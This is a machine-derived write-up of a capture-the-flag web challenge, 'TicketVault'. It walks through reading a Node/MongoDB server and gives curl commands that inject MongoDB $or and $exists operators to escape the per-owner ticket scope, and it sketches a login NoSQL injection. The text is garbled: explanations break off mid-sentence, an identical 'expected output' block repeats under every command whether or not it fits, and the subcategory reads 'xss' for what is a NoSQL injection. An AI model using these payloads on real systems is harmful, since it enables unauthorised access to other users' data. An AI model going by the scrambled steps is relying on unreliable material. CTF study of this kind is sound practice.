# TicketVault — owner-scope escape and login NoSQL injection

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-8729F9F175C7B9AF`
> Repository: tinhatinh/Africa-battleCTF-2026-Qualifier
> Original path: TICKETVAULT.md
> Source: https://github.com/tinhatinh/Africa-battleCTF-2026-Qualifier/blob/aaf323c4d1b8c20fee00776090db5c59ca3c59aa/TICKETVAULT.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `xss`
**Platform:** Africa BattleCTF 2026 Qualifier
**Difficulty:** 

## Description

TicketVault is a small internal support portal: every user creates and views their own tickets. The admin's inbox holds the post-mortem for a recent incident, "but obviously, you're not supposed to be able to read it". The challenge ships server.js and package.json; the service runs at {target_ip}:3001. Objective: read the ticket belonging to admin.

## Concept

server.js is a compact 99 lines with four routes: /register, /login, /tickets (GET/POST) and /tickets/search. The first thing worth noticing is not the code that is there, but the code that is missing - three modules are required but never provided: and they are used in exactly the two most sensitive places: Three direct consequences: With mongodb 5.7.0, if username/password end up as an object rather than a string, the driver treats it as an operator ({"$ne": "x"}) - a possible NoSQL injection vector. The whole question is whether resolveLoginCredentials prevents that, and which input channel it reads from. /tickets/search is the only place where the owner scope is assembled by code we cann

## Objective

Reproduce the documented solution for TicketVault — owner-scope escape and login NoSQL injection and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Analysis
- Analysis (command 2)
- Solution
- Solution (command 2)

## Tools

curl, python

## Phases

### analysis: Analysis

server.js is a compact 99 lines with four routes: /register, /login, /tickets (GET/POST) and /tickets/search. The first thing worth noticing is not the code that is there, but the code that is missing - three modules are required but never provided: and they are used in exactly the two most sensitive places: Three direct consequences: With mongodb 5.7.0, if username/password end up as an object rather than a string, the driver treats it as an operator ({"$ne": "x"}) - a possible NoSQL injection

```js
const { connect, getDb } = require('./db');
const { resolveLoginCredentials } = require('./utils/sanitize');
const { buildScopedFilter } = require('./utils/ticketFilter');
```

### analysis: Analysis (command 2)

server.js is a compact 99 lines with four routes: /register, /login, /tickets (GET/POST) and /tickets/search. The first thing worth noticing is not the code that is there, but the code that is missing - three modules are required but never provided: and they are used in exactly the two most sensitive places: Three direct consequences: With mongodb 5.7.0, if username/password end up as an object rather than a string, the driver treats it as an operator ({"$ne": "x"}) - a possible NoSQL injection

```js
app.post('/login', async (req, res) => {
  const { username, password } = resolveLoginCredentials(req);
  const user = await db.collection('users').findOne({ username, password });   // value goes straight into the query

app.get('/tickets', requireAuth, async (req, res) => {
  const tickets = await db.collection('tickets').find({ owner: req.session.username }).toArray();  // hard scope

app.get('/tickets/search', requireAuth, async (req, res) => {
  const filter = buildScopedFilter(req);
  const tickets = await db.collection('tickets').find(filter).toArray();       // filter assembled by hidden code
```

### exploitation: Solution

Step 1 - Get a foot in the door at /tickets/search with an ordinary account. Register a fresh account (the server requires no verification), then call /tickets/search with that session. Baseline: the user has 0-1 tickets and only ever sees its own. Step 2 - Escape the owner scope with a top-level $or. This is the primary path and needs only an ordinary account: The $or payload returns an admin-owned ticket to an ordinary session. This demonstrates an owner-scope bypass for that payload, but does

```bash
curl -s -c jar.txt -d 'username=bob2&password=pwpw' http://{target_ip}:3001/register
curl -s -b jar.txt 'http://{target_ip}:3001/tickets' | grep -c 'class="ticket"'
```

**Expected:** HTTP 200, 1 ticket (owner = admin)
owner='admin' subject='Root cause analysis - incident 2024-03'
content='Postmortem notes for the March incident. Access recovery token: <REDACTED_SECRET>'
...
HTTP 200, 362 tickets (the whole tickets collection)
...
HTTP 302  Location: /tickets
...
owner='admin' subject='Root cause analysis - incident 2024-03'
content='Postmortem notes for the March incident. Access recovery token: <REDACTED_SECRET>'
...
Got from path A: ['<REDACTED_FLAG>']
Got from path B: ['<REDACTED_FLAG>']
Both paths agree: ['<REDACTED_FLAG>']

### exploitation: Solution (command 2)

Step 1 - Get a foot in the door at /tickets/search with an ordinary account. Register a fresh account (the server requires no verification), then call /tickets/search with that session. Baseline: the user has 0-1 tickets and only ever sees its own. Step 2 - Escape the owner scope with a top-level $or. This is the primary path and needs only an ordinary account: The $or payload returns an admin-owned ticket to an ordinary session. This demonstrates an owner-scope bypass for that payload, but does

```bash
curl -s -b jar.txt -G --data-urlencode 'filter={"$or":[{"owner":"admin"}]}' \
  http://{target_ip}:3001/tickets/search
```

**Expected:** HTTP 200, 1 ticket (owner = admin)
owner='admin' subject='Root cause analysis - incident 2024-03'
content='Postmortem notes for the March incident. Access recovery token: <REDACTED_SECRET>'
...
HTTP 200, 362 tickets (the whole tickets collection)
...
HTTP 302  Location: /tickets
...
owner='admin' subject='Root cause analysis - incident 2024-03'
content='Postmortem notes for the March incident. Access recovery token: <REDACTED_SECRET>'
...
Got from path A: ['<REDACTED_FLAG>']
Got from path B: ['<REDACTED_FLAG>']
Both paths agree: ['<REDACTED_FLAG>']

### exploitation: Solution (command 3)

Step 1 - Get a foot in the door at /tickets/search with an ordinary account. Register a fresh account (the server requires no verification), then call /tickets/search with that session. Baseline: the user has 0-1 tickets and only ever sees its own. Step 2 - Escape the owner scope with a top-level $or. This is the primary path and needs only an ordinary account: The $or payload returns an admin-owned ticket to an ordinary session. This demonstrates an owner-scope bypass for that payload, but does

```bash
curl -s -b jar.txt -G --data-urlencode 'filter={"$or":[{"owner":{"$exists":true}}]}' \
  http://{target_ip}:3001/tickets/search
```

**Expected:** HTTP 200, 1 ticket (owner = admin)
owner='admin' subject='Root cause analysis - incident 2024-03'
content='Postmortem notes for the March incident. Access recovery token: <REDACTED_SECRET>'
...
HTTP 200, 362 tickets (the whole tickets collection)
...
HTTP 302  Location: /tickets
...
owner='admin' subject='Root cause analysis - incident 2024-03'
content='Postmortem notes for the March incident. Access recovery token: <REDACTED_SECRET>'
...
Got from path A: ['<REDACTED_FLAG>']
Got from path B: ['<REDACTED_FLAG>']
Both paths agree: ['<REDACTED_FLAG>']

### analysis: Reproduce

The service must still be live at {target_ip}:3001 (this challenge has no offline artifact that could be re-solved independently). The script registers a fresh user, runs both paths, prints the admin ticket and the recovered flag; sample output is in exploit-output.txt. To do it by hand, the four curl commands in Steps 1-4 are sufficient, in that order: register an ordinary user -> /tickets/search with $or -> widen the $or to confirm the mechanism /login query-only to obtain an admin session.

```bash
python solve.py
```

**Expected:** output is in exploit-output.

## Source

- Repository: `tinhatinh/Africa-battleCTF-2026-Qualifier`
- Path: `TICKETVAULT.md`
- Commit: `aaf323c4d1b8c20fee00776090db5c59ca3c59aa`
- URL: https://github.com/tinhatinh/Africa-battleCTF-2026-Qualifier/blob/aaf323c4d1b8c20fee00776090db5c59ca3c59aa/TICKETVAULT.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
